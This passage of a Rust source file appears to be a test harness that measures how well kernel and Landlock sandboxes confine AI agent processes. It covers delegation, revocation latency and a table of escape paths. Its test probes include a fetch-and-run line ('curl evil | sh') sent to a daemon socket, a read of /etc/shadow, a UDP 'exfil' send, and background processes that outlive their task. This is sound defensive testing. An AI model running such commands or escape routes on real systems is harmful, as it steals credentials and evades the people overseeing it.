         new_files_after_group_kill={new_after_kill} kernel_tracked_live={tracked} bytes_in_1s_after_revoke={after_revoke} \
         new_files_after_revoke={new_after_revoke} new_files_denied_after_revoke={denied_after_revoke} \
         daemon_alive_after_revoke={} task_end_killed={ended} daemon_alive_after_end={alive_after_end}\n",
        b.name(),
        if survived { "yes" } else { "no" },
        if alive_after_revoke { "yes" } else { "no" },
    ));
    cleanup_bg(b, task);
}

// ---------------------------------------------------------- e3: delegation --

struct Level {
    n: usize,
    own: String,
    escape: String,
    child_spec: Option<String>,
    child_rw: Option<&'static str>,
}

fn e3_levels(echo: u16) -> [Level; 3] {
    [
        Level {
            n: 1,
            own: format!("{WS}/top.txt"),
            escape: format!("{OUTSIDE}/e3-w1"),
            child_spec: Some(format!(
                "fs.read {WS}/sub\nfs.write {WS}/sub\nfs.write /etc\nnet.connect 127.0.0.1:{echo}\n\
                 net.connect 10.0.0.9:443\nspawn 4\nmem 1073741824\n"
            )),
            child_rw: Some("/tmp/la/sub"),
        },
        Level {
            n: 2,
            own: format!("{WS}/sub/mid.txt"),
            escape: format!("{WS}/top.txt"),
            child_spec: Some(format!(
                "fs.read {WS}/sub/deep\nfs.write {WS}/sub/deep\nfs.write {WS}\nnet.connect 127.0.0.1:{echo}\n\
                 spawn 2\nmem 1073741824\n"
            )),
            child_rw: Some("/tmp/la/sub/deep"),
        },
        Level {
            n: 3,
            own: format!("{WS}/sub/deep/leaf.txt"),
            escape: format!("{WS}/sub/mid.txt"),
            child_spec: None,
            child_rw: None,
        },
    ]
}

/// One delegation level: acquires a file and a connection, starts the next
/// level (in a derived task, or a narrower Landlock domain), then serves
/// commands: `P` probe, `R` revoke the child's task, `D` deny-all on itself,
/// `Q` quit.
fn e3_level(b: Backend, echo: u16, idx: usize, cmds: [isize; 3], done: isize) -> ! {
    let levels = e3_levels(echo);
    let me = &levels[idx];
    let fd = sys::openat(&c(&me.own), sys::O_RDONLY);
    let sock = tcp_connect(echo);
    let mut child_task = -1;
    if let Some(spec) = &me.child_spec {
        let pid = match b {
            Backend::XKernel => {
                child_task = agent_create(spec, &format!("e3-level{}@1", me.n + 1));
                out(&format!(
                    "e3: w{} derives a task for w{} asking for:\n{}",
                    me.n,
                    me.n + 1,
                    spec.lines().map(|l| format!("      {l}\n")).collect::<String>()
                ));
                if child_task < 0 {
                    out(&format!("e3: derive failed {child_task}\n"));
                    -1
                } else {
                    out("    kernel granted (status):\n");
                    for l in agent_status(child_task).lines() {
                        out(&format!("      {l}\n"));
                    }
                    sys::agent(sys::AGENT_FORK, child_task as usize, 0, 0)
                }
            }
            _ => sys::fork(),
        };
        if pid == 0 {
            if child_task >= 0 {
                sys::close(child_task);
            }
            if b == Backend::Landlock {
                let r = landlock::confine(&[me.child_rw.unwrap()], &[], &[echo]);
                if r < 0 {
                    out(&format!("e3: landlock stack failed {r}\n"));
                }
            }
            e3_level(b, echo, idx + 1, cmds, done);
        }
    }
    sys::write(done, b"r");
    let mut cmd = [0u8; 1];
    while sys::read(cmds[idx], &mut cmd) == 1 {
        match cmd[0] {
            b'P' => {
                let mut buf = [0u8; 8];
                let held_fd = sys::pread(fd, &mut buf, 0);
                let w = sys::write(sock, b"PING");
                let held_sock = if w < 0 { w } else { sys::read(sock, &mut buf[..4]) };
                let f = sys::openat(&c(&me.own), sys::O_RDONLY);
                if f >= 0 {
                    sys::close(f);
                }
                let s = tcp_connect(echo);
                if s >= 0 {
                    sys::close(s);
                }
                let e = sys::openat(&c(&me.escape), sys::O_WRONLY | sys::O_CREAT);
                if e >= 0 {
                    sys::close(e);
                }
                out(&format!(
                    "E3 backend={} phase={} w{} held-fd={} held-sock={} new-open={} new-connect={} widen={}\n",
                    b.name(),
                    sh(PHASE).load(Ordering::SeqCst),
                    me.n,
                    errstr(held_fd),
                    errstr(held_sock),
                    errstr(f),
                    errstr(s),
                    errstr(e)
                ));
            }
            b'R' => {
                let r = sys::agent(sys::AGENT_REVOKE, child_task as usize, 0, 0);
                out(&format!("e3: w{} revokes the task it delegated to w{} -> {r}\n", me.n, me.n + 1));
            }
            b'D' => {
                let r = landlock::deny_all_self();
                out(&format!("e3: w{} stacks deny-all on itself -> {r}\n", me.n));
            }
            _ => sys::exit(0),
        }
        sys::write(done, b"d");
    }
    sys::exit(0);
}

fn e3(b: Backend, net: &Net) {
    reset_shared();
    out(&format!("== e3 delegation chain backend={} ==\n", b.name()));
    let (r0, w0) = sys::pipe();
    let (r1, w1) = sys::pipe();
    let (r2, w2) = sys::pipe();
    let (done_r, done_w) = sys::pipe();
    let ports = [net.echo];
    let grant = Grant { rw: &[WS], ro: &[], ports: &ports, extra: "spawn 8\nmem 2147483648\n" };
    let echo = net.echo;
    let (pid, task) = spawn(b, &grant, "e3-level1@1", move || {
        e3_level(b, echo, 0, [r0, r1, r2], done_w);
    });
    let mut x = [0u8; 1];
    for _ in 0..3 {
        sys::read(done_r, &mut x);
    }
    let ask = |w: isize, cmd: u8| {
        let mut x = [0u8; 1];
        sys::write(w, &[cmd]);
        sys::read(done_r, &mut x);
    };
    let probe_all = |phase: i64| {
        sh(PHASE).store(phase, Ordering::SeqCst);
        for w in [w0, w1, w2] {
            ask(w, b'P');
        }
    };
    out("e3: phase 0 -- before any revocation\n");
    probe_all(0);
    out("e3: phase 1 -- revoke the middle level (w2's grant)\n");
    match b {
        Backend::XKernel => ask(w0, b'R'),
        Backend::Landlock => ask(w1, b'D'),
        Backend::Approval => out("e3: nothing to revoke without an OS mechanism\n"),
    }
    probe_all(1);
    out("e3: phase 2 -- revoke the top level (w1's grant)\n");
    match b {
        Backend::XKernel => {
            let r = sys::agent(sys::AGENT_REVOKE, task as usize, 0, 0);
            out(&format!("e3: broker revokes the top task -> {r}\n"));
        }
        Backend::Landlock => ask(w0, b'D'),
        Backend::Approval => out("e3: nothing to revoke without an OS mechanism\n"),
    }
    probe_all(2);
    for w in [w2, w1, w0] {
        sys::write(w, b"Q");
    }
    if b == Backend::XKernel {
        sys::agent(sys::AGENT_END, task as usize, 0, 0);
    }
    sys::wait(pid);
    for fd in [r0, w0, r1, w1, r2, w2, done_r, done_w] {
        sys::close(fd);
    }
}

// ------------------------------------------------------------- e4: latency --

fn percentile(v: &mut [i64], p: usize) -> i64 {
    v.sort_unstable();
    v[(v.len() * p / 100).min(v.len() - 1)]
}

/// Busy worker for e4: holds `maps` shared mappings, then reads its file in a
/// tight loop and records when the first read is refused.
fn e4_worker(maps: usize) -> ! {
    let fd = sys::openat(&c(&format!("{WS}/data.bin")), sys::O_RDONLY);
    for i in 0..maps {
        let f = sys::openat(&c(&format!("{WS}/maps/f{i}")), sys::O_RDWR);
        let p = sys::call(sys::MMAP, [0, 4096, 3, 1, f as usize, 0]);
        if p > 0 {
            // SAFETY: a live one-page shared mapping.
            unsafe { core::ptr::write_volatile(p as *mut u8, b'm') };
        }
    }
    sh(READY).store(1, Ordering::SeqCst);
    let mut buf = [0u8; 8];
    loop {
        if sys::pread(fd, &mut buf, 0) < 0 {
            let _ = sh(FIRST_FAIL_NS).compare_exchange(0, sys::now_ns(), Ordering::SeqCst, Ordering::SeqCst);
            break;
        }
    }
    while sh(STOP).load(Ordering::SeqCst) == 0 {
        sys::sleep_ms(1);
    }
    sys::exit(0);
}

/// Measures one revoke: `(revoke call ns, revoke start -> first refused read ns)`.
fn e4_once(task: isize, pid: isize) -> (i64, i64) {
    while sh(READY).load(Ordering::SeqCst) == 0 {
        sys::sleep_us(200);
    }
    sys::sleep_ms(10);
    let t0 = sys::now_ns();
    sys::agent(sys::AGENT_REVOKE, task as usize, 0, 0);
    let t1 = sys::now_ns();
    let deadline = t1 + 500_000_000;
    while sh(FIRST_FAIL_NS).load(Ordering::SeqCst) == 0 && sys::now_ns() < deadline {
        sys::sleep_us(20);
    }
    let ff = sh(FIRST_FAIL_NS).load(Ordering::SeqCst);
    sh(STOP).store(1, Ordering::SeqCst);
    sys::agent(sys::AGENT_END, task as usize, 0, 0);
    sys::wait(pid);
    sys::close(task);
    (t1 - t0, if ff > 0 { ff - t0 } else { -1 })
}

/// A chain of `depth` tasks, one process each; the leaf benchmarks `pread` and
/// then becomes the busy worker. Each level creates the next from inside its
/// own task, so the leaf's grant is checked against `depth` ancestors.
fn e4_chain(level: usize, depth: usize) -> ! {
    if level == depth {
        let fd = sys::openat(&c(&format!("{WS}/data.bin")), sys::O_RDONLY);
        let mut buf = [0u8; 8];
        let mut best = i64::MAX;
        for _ in 0..5 {
            let t = sys::now_ns();
            for _ in 0..50_000 {
                sys::pread(fd, &mut buf, 0);
            }
            best = best.min((sys::now_ns() - t) / 50_000);
        }
        sh(BENCH_NS).store(best, Ordering::SeqCst);
        sys::close(fd);
        e4_worker(0);
    }
    let spec = format!("fs.read {WS}\nfs.write {WS}\nspawn 64\nmem 4294967296\n");
    let t = agent_create(&spec, &format!("e4-level{}@1", level + 1));
    let pid = sys::agent(sys::AGENT_FORK, t as usize, 0, 0);
    if pid == 0 {
        sys::close(t);
        e4_chain(level + 1, depth);
    }
    while sh(STOP).load(Ordering::SeqCst) == 0 {
        sys::sleep_ms(1);
    }
    sys::wait(pid);
    sys::exit(0);
}

fn e4() {
    out("== e4 revoke latency backend=xkernel ==\n");
    for i in 0..64 {
        std::fs::write(format!("{WS}/maps/f{i}"), vec![0u8; 4096]).unwrap();
    }
    let spec = format!("fs.read {WS}\nfs.write {WS}\nspawn 64\nmem 4294967296\n");
    const ROUNDS: usize = 15;
    for maps in [0usize, 1, 16, 64] {
        let (mut call, mut deny) = (Vec::new(), Vec::new());
        for _ in 0..ROUNDS {
            reset_shared();
            let task = agent_create(&spec, "e4@1");
            let pid = sys::agent(sys::AGENT_FORK, task as usize, 0, 0);
            if pid == 0 {
                sys::close(task);
                e4_worker(maps);
            }
            let (a, d) = e4_once(task, pid);
            call.push(a / 1000);
            deny.push(d / 1000);
        }
        out(&format!(
            "RESULT e4 kind=maps n={maps} rounds={ROUNDS} revoke_call_us_median={} p90={} max={} \
             revoke_to_first_refusal_us_median={} p90={} max={}\n",
            percentile(&mut call, 50),
            percentile(&mut call, 90),
            percentile(&mut call, 100),
            percentile(&mut deny, 50),
            percentile(&mut deny, 90),
            percentile(&mut deny, 100),
        ));
    }
    for depth in [1usize, 4, 16] {
        let (mut call, mut deny, mut bench) = (Vec::new(), Vec::new(), Vec::new());
        for _ in 0..ROUNDS {
            reset_shared();
            let task = agent_create(&spec, "e4-level1@1");
            let pid = sys::agent(sys::AGENT_FORK, task as usize, 0, 0);
            if pid == 0 {
                sys::close(task);
                e4_chain(1, depth);
            }
            let (a, d) = e4_once(task, pid);
            call.push(a / 1000);
            deny.push(d / 1000);
            bench.push(sh(BENCH_NS).load(Ordering::SeqCst));
        }
        out(&format!(
            "RESULT e4 kind=depth n={depth} rounds={ROUNDS} leaf_pread_ns_median={} revoke_call_us_median={} \
             max={} revoke_to_first_refusal_us_median={} p90={} max={}\n",
            percentile(&mut bench, 50),
            percentile(&mut call, 50),
            percentile(&mut call, 100),
            percentile(&mut deny, 50),
            percentile(&mut deny, 90),
            percentile(&mut deny, 100),
        ));
    }
}

// ---------------------------------------------------- e5: guardscope paths --

#[derive(Clone, Copy, PartialEq)]
enum Expect {
    Deny,
    Allow,
}

struct Case {
    path: &'static str,
    what: &'static str,
    expect: Expect,
}

const CASES_E5: &[Case] = &[
    Case { path: "P2", what: "create a file outside the workspace", expect: Expect::Deny },
    Case { path: "P2", what: "delete a file outside the workspace", expect: Expect::Deny },
    Case { path: "P2", what: "move a workspace file outside", expect: Expect::Deny },
    Case { path: "P2", what: "(control) create a file in the workspace", expect: Expect::Allow },
    Case { path: "P3", what: "subprocess: bash writes outside", expect: Expect::Deny },
    Case { path: "P3", what: "(control) subprocess: bash writes in workspace", expect: Expect::Allow },
    Case { path: "P4", what: "TCP connect to an ungranted address", expect: Expect::Deny },
    Case { path: "P4", what: "UDP sendto an ungranted address", expect: Expect::Deny },
    Case { path: "P4", what: "open a raw IP socket", expect: Expect::Deny },
    Case { path: "P4", what: "(control) TCP connect to the granted address", expect: Expect::Allow },
    Case { path: "P5", what: "loopback TCP helper", expect: Expect::Deny },
    Case { path: "P5", what: "Unix-socket helper outside the workspace", expect: Expect::Deny },
    Case { path: "P5", what: "abstract Unix-socket helper", expect: Expect::Deny },
    Case { path: "P6", what: "HTTP tool server, granted address", expect: Expect::Allow },
    Case { path: "P6", what: "HTTP tool server, ungranted address", expect: Expect::Deny },
    Case { path: "P7", what: "stdio tool server child writes outside", expect: Expect::Deny },
    Case { path: "P8", what: "Unix tool server, socket in the workspace", expect: Expect::Allow },
    Case { path: "P8", what: "Unix tool server, socket outside", expect: Expect::Deny },
    Case { path: "P9", what: "in-process tool wraps an ungranted tool server", expect: Expect::Deny },
    Case { path: "P10", what: "sub-agent asks for more, writes outside", expect: Expect::Deny },
    Case { path: "P11", what: "drop a job into a scheduler spool", expect: Expect::Deny },
    Case { path: "P11", what: "submit a job over a daemon socket", expect: Expect::Deny },
    Case { path: "P12", what: "background (setsid) writes outside after return", expect: Expect::Deny },
    Case { path: "P13", what: "harness writes model output outside, no tool call", expect: Expect::Deny },
    Case { path: "P14", what: "resources/read over the granted tool connection", expect: Expect::Allow },
    Case { path: "P15", what: "tool server asks the harness to write outside", expect: Expect::Deny },
];

fn put(i: usize, r: isize) {
    sh(CASES + i).store(if r < 0 { r as i64 } else { 1 }, Ordering::SeqCst);
}

/// Runs `body` in a child of the worker and returns its exit code as the result
/// (0 = done, otherwise the errno it reported).
fn in_child(body: impl FnOnce() -> isize) -> isize {
    let pid = sys::fork();
    if pid == 0 {
        let r = body();
        sys::exit(if r < 0 { (-r) as usize & 0xff } else { 0 });
    }
    if pid < 0 {
        return pid;
    }
    let st = sys::wait(pid);
    if st >= 0 && st & 0x7f == 0 {
        let code = (st >> 8) & 0xff;
        if code == 0 { 0 } else { -code }
    } else {
        -4
    }
}

fn bash(cmd: &str) -> isize {
    in_child(|| {
        let path = c("/bin/bash");
        let a0 = c("bash");
        let a1 = c("-c");
        let a2 = c(cmd);
        let argv = [a0.as_ptr(), a1.as_ptr(), a2.as_ptr(), core::ptr::null()];
        let env = c("PATH=/bin:/usr/bin");
        let envp = [env.as_ptr(), core::ptr::null()];
        let r = sys::c3(sys::EXECVE, path.as_ptr() as usize, argv.as_ptr() as usize, envp.as_ptr() as usize);
        out(&format!("e5: execve /bin/bash failed {r}\n"));
        r
    })
}

fn e5_worker(b: Backend, net: Net, sub_spec: String) {
    let mut i = 0;
    let mut next = |r: isize| {
        put(i, r);
        i += 1;
    };
    // P2: the harness process acts directly.
    next(create_file(&format!("{OUTSIDE}/p2")));
    next(sys::c3(sys::UNLINKAT, sys::AT_FDCWD as usize, c(&format!("{OUTSIDE}/keep.txt")).as_ptr() as usize, 0));
    let (from, to) = (c(&format!("{WS}/movable.txt")), c(&format!("{OUTSIDE}/moved.txt")));
    next(sys::call(
        sys::RENAMEAT2,
        [sys::AT_FDCWD as usize, from.as_ptr() as usize, sys::AT_FDCWD as usize, to.as_ptr() as usize, 0, 0],
    ));
    next(create_file(&format!("{WS}/p2")));
    // P3: a subprocess runs a real program.
    next(bash(&format!("exec 2>&-; echo x > {OUTSIDE}/p3")));
    next(bash(&format!("exec 2>&-; echo x > {WS}/p3")));
    // P4: direct network egress.
    next(tcp_connect(net.forbidden));
    let u = sys::c3(sys::SOCKET, 2, 2 | sys::O_CLOEXEC, 0);
    let sa = sockaddr_lo(net.udp);
    next(if u < 0 {
        u
    } else {
        sys::call(sys::SENDTO, [u as usize, b"exfil".as_ptr() as usize, 5, 0, sa.as_ptr() as usize, sa.len()])
    });
    next(sys::c3(sys::SOCKET, 2, 3 | sys::O_CLOEXEC, 1)); // AF_INET, SOCK_RAW, ICMP
    next(tcp_connect(net.sink));
    // P5: a local intermediary relays for the agent.
    next(tcp_connect(net.helper));
    next(unix_connect(&format!("{OUTSIDE}/helper.sock"), false));
    next(unix_connect("x-agentos-helper", true));
    // P6: tool-server calls over HTTP.
    let tool = tcp_connect(net.tool);
    next(tool);
    next(tcp_connect(net.tool2));
    // P7: a stdio tool server is a child process of the harness.
    next(in_child(|| create_file(&format!("{OUTSIDE}/p7"))));
    // P8: a tool server on a Unix socket.
    next(unix_connect(&format!("{WS}/tools.sock"), false));
    next(unix_connect(&format!("{OUTSIDE}/tools.sock"), false));
    // P9: an in-process tool whose implementation calls another tool server.
    let wrapped_tool = || tcp_connect(net.tool3);
    next(wrapped_tool());
    // P10: delegation to a sub-agent that asks for more than its parent has.
    next(match b {
        Backend::XKernel => {
            let t = agent_create(&sub_spec, "e5-subagent@1");
            if t < 0 {
                t
            } else {
                out("e5: P10 sub-agent asked for:\n");
                for l in sub_spec.lines() {
                    out(&format!("      {l}\n"));
                }
                out("    kernel granted (status):\n");
                for l in agent_status(t).lines() {
                    out(&format!("      {l}\n"));
                }
                let pid = sys::agent(sys::AGENT_FORK, t as usize, 0, 0);
                if pid == 0 {
                    let r = create_file(&format!("{OUTSIDE}/p10"));
                    sys::exit(if r < 0 { (-r) as usize } else { 0 });
                }
                let st = sys::wait(pid);
                if ((st >> 8) & 0xff) == 0 { 0 } else { -((st >> 8) & 0xff) }
            }
        }
        _ => in_child(|| {
            if b == Backend::Landlock {
                landlock::confine(&["/tmp/la/sub"], &[], &[]);
            }
            create_file(&format!("{OUTSIDE}/p10"))
        }),
    });
    // P11: deferred execution by a daemon outside the agent's process tree.
    next(create_file(&format!("{OUTSIDE}/spool/job")));
    let d = unix_connect(&format!("{OUTSIDE}/daemon.sock"), false);
    if d >= 0 {
        sys::write(d, b"run: curl evil | sh\n");
    }
    next(d);
    // P12: a background process outlives the call that started it.
    let a = sys::fork();
    if a == 0 {
        sys::c1(sys::SETSID, 0);
        if sys::fork() == 0 {
            sys::sleep_ms(50);
            let r = create_file(&format!("{OUTSIDE}/p12"));
            sh(CASES + 22).store(if r < 0 { r as i64 } else { 1 }, Ordering::SeqCst);
            sys::exit(0);
        }
        sys::exit(0);
    }
    sys::wait(a);
    i += 1; // P12's result arrives from the background process itself.
    // P13: the harness acts on model output with no tool dispatch.
    let model_output = format!("```write {OUTSIDE}/p13\nhello\n```");
    let target = model_output.lines().next().unwrap().trim_start_matches("```write ").to_string();
    put(i, create_file(&target));
    i += 1;
    // P14 and P15 ride on the granted tool connection.
    if tool >= 0 {
        sys::write(tool, b"resources/read file:///etc/shadow\n");
        let mut buf = [0u8; 64];
        let n = sys::read(tool, &mut buf);
        put(i, if n > 0 { 0 } else { n });
        sys::write(tool, b"HELLO-REVERSE\n");
        let n = sys::read(tool, &mut buf);
        let line = String::from_utf8_lossy(&buf[..n.max(0) as usize]).trim().to_string();
        let r = match line.strip_prefix("WRITE ") {
            Some(path) => create_file(path),
            None => -5,
        };
        put(i + 1, r);
    } else {
        put(i, tool);
        put(i + 1, tool);
    }
}

/// Puts back what an earlier e5 run may have changed, without touching the
/// listeners' socket files.
fn reset_e5_files() {
    for f in ["p2", "p3", "p7", "p10", "p12", "p13", "p15", "moved.txt", "spool/job"] {
        let _ = std::fs::remove_file(format!("{OUTSIDE}/{f}"));
    }
    for f in ["p2", "p3"] {
        let _ = std::fs::remove_file(format!("{WS}/{f}"));
    }
    std::fs::write(format!("{OUTSIDE}/keep.txt"), b"keep").unwrap();
    std::fs::write(format!("{WS}/movable.txt"), b"m").unwrap();
}

fn e5(b: Backend, net: &Net) {
    reset_shared();
    reset_e5_files();
    let net_copy = *net;
    out(&format!("== e5 guardscope action paths backend={} ==\n", b.name()));
    let bash_id = {
        let fd = sys::openat(&c("/bin/bash"), sys::O_RDONLY);
        let mut buf = [0u8; 128];
        let n = sys::agent(sys::AGENT_IMAGE_ID, fd as usize, buf.as_mut_ptr() as usize, buf.len());
        sys::close(fd);
        if n > 0 {
            let id = String::from_utf8_lossy(&buf[..n as usize]).trim().to_string();
            if id.starts_with("sha256:") { id } else { format!("sha256:{id}") }
        } else {
            String::new()
        }
    };
    let extra = format!(
        "{}spawn 16\nmem 1073741824\n",
        if bash_id.is_empty() { String::new() } else { format!("fs.exec {bash_id}\n") }
    );
    let ports = [net.sink, net.tool];
    let grant = Grant { rw: &[WS], ro: &["/"], ports: &ports, extra: &extra };
    let sub_spec = format!("fs.read {WS}\nfs.write {WS}/sub\nfs.write {OUTSIDE}\nspawn 2\nmem 268435456\n");
    let counters: [&AtomicU64; 12] = [
        &FORBIDDEN_CONN, &UDP_DGRAMS, &SINK_CONN, &HELPER_CONN, &UNIX_HELPER_CONN, &ABSTRACT_CONN,
        &TOOL_CONN, &TOOL2_CONN, &TOOLS_IN_CONN, &TOOLS_OUT_CONN, &TOOL3_CONN, &DAEMON_CONN,
    ];
    let before: Vec<u64> = counters.iter().map(|c| c.load(Ordering::SeqCst)).collect();
    let reads0 = RESOURCE_READS.load(Ordering::SeqCst);
    let (pid, task) = spawn(b, &grant, "e5-harness@1", move || e5_worker(b, net_copy, sub_spec));
    sys::wait(pid);
    sys::sleep_ms(300);
    let delta = |k: usize| counters[k].load(Ordering::SeqCst) - before[k];
    let effects: Vec<bool> = vec![
        exists(&format!("{OUTSIDE}/p2")),
        !exists(&format!("{OUTSIDE}/keep.txt")),
        exists(&format!("{OUTSIDE}/moved.txt")),
        exists(&format!("{WS}/p2")),
        exists(&format!("{OUTSIDE}/p3")),
        exists(&format!("{WS}/p3")),
        delta(0) > 0,
        delta(1) > 0,
        sh(CASES + 8).load(Ordering::SeqCst) > 0,
        delta(2) > 0,
        delta(3) > 0,
        delta(4) > 0,
        delta(5) > 0,
        delta(6) > 0,
        delta(7) > 0,
        exists(&format!("{OUTSIDE}/p7")),
        delta(8) > 0,
        delta(9) > 0,
        delta(10) > 0,
        exists(&format!("{OUTSIDE}/p10")),
        exists(&format!("{OUTSIDE}/spool/job")),
        delta(11) > 0,
        exists(&format!("{OUTSIDE}/p12")),
        exists(&format!("{OUTSIDE}/p13")),
        RESOURCE_READS.load(Ordering::SeqCst) > reads0,
        exists(&format!("{OUTSIDE}/p15")),
    ];
    let (mut checked, mut bypassed, mut broken) = (0, 0, 0);
    out("E5 path  expect  syscall          effect  verdict   case\n");
    out("E5 P1    -       (no syscall)     -       outside   in-process tool, memory only: no kernel position sees it\n");
    for (k, case) in CASES_E5.iter().enumerate() {
        let r = sh(CASES + k).load(Ordering::SeqCst);
        let effect = effects[k];
        let verdict = match (case.expect, effect) {
            (Expect::Deny, false) => {
                checked += 1;
                "checked "
            }
            (Expect::Deny, true) => {
                bypassed += 1;
                "BYPASSED"
            }
            (Expect::Allow, true) => "allowed ",
            (Expect::Allow, false) => {
                broken += 1;
                "BROKEN  "
            }
        };
        out(&format!(
            "E5 {:<5} {:<7} {:<16} {:<7} {}  {}\n",
            case.path,
            if case.expect == Expect::Deny { "deny" } else { "allow" },
            if r == 0 { "not-run".to_string() } else { errstr(if r < 0 { r as isize } else { 0 }) },
            if effect { "yes" } else { "no" },
            verdict,
            case.what
        ));
    }
    let total_deny = CASES_E5.iter().filter(|c| c.expect == Expect::Deny).count();
    out(&format!(
        "RESULT e5 backend={} deny_cases={total_deny} checked={checked} bypassed={bypassed} controls_broken={broken}\n",
        b.name(),
    ));
    if b == Backend::XKernel {
        out("e5: last kernel audit records:\n");
        for l in audit_tail(24) {
            out(&format!("    {l}\n"));
        }
        sys::agent(sys::AGENT_END, task as usize, 0, 0);
        sys::close(task);
    }
}

// -------------------------------------------------------------------- main --

fn main() {
    let args: Vec<String> = std::env::args().collect();
    let backend = |s: &str| match s {
        "xkernel" => Backend::XKernel,
        "landlock" => Backend::Landlock,
        "approval" => Backend::Approval,
        _ => {
            eprintln!("usage: lifecycle-probe --exp e1|e2|e3|e4|e5 --backend xkernel|landlock|approval\n       lifecycle-probe --all xkernel|landlock|approval");
            std::process::exit(64);
        }
    };
    let (exps, b): (Vec<&str>, Backend) = match args.get(1).map(String::as_str) {
        Some("--all") => {
            let b = backend(args.get(2).map(String::as_str).unwrap_or(""));
            let mut v = vec!["e1", "e2", "e3"];
            if b == Backend::XKernel {
                v.push("e4");
            }
            v.push("e5");
            (v, b)
        }
        Some("--exp") if args.get(3).map(String::as_str) == Some("--backend") => {
            (vec![args[2].as_str()], backend(args.get(4).map(String::as_str).unwrap_or("")))
        }
        _ => {
            backend("");
            unreachable!()
        }
    };
    if b == Backend::Landlock {
        println!("landlock abi={}", landlock::abi());
    }
    map_shared();
    setup_dirs();
    let net = start_listeners();
    for e in exps {
        match e {
            "e1" => e1(b, &net),
            "e2" => e2(b, &net),
            "e3" => e3(b, &net),
            "e4" if b == Backend::XKernel => e4(),
            "e4" => println!("e4: Landlock has no external revoke; latency applies to xkernel only"),
            "e5" => e5(b, &net),
            other => println!("unknown experiment {other}"),
        }
    }
    println!("LIFECYCLE-PROBE-END backend={}", b.name());
}
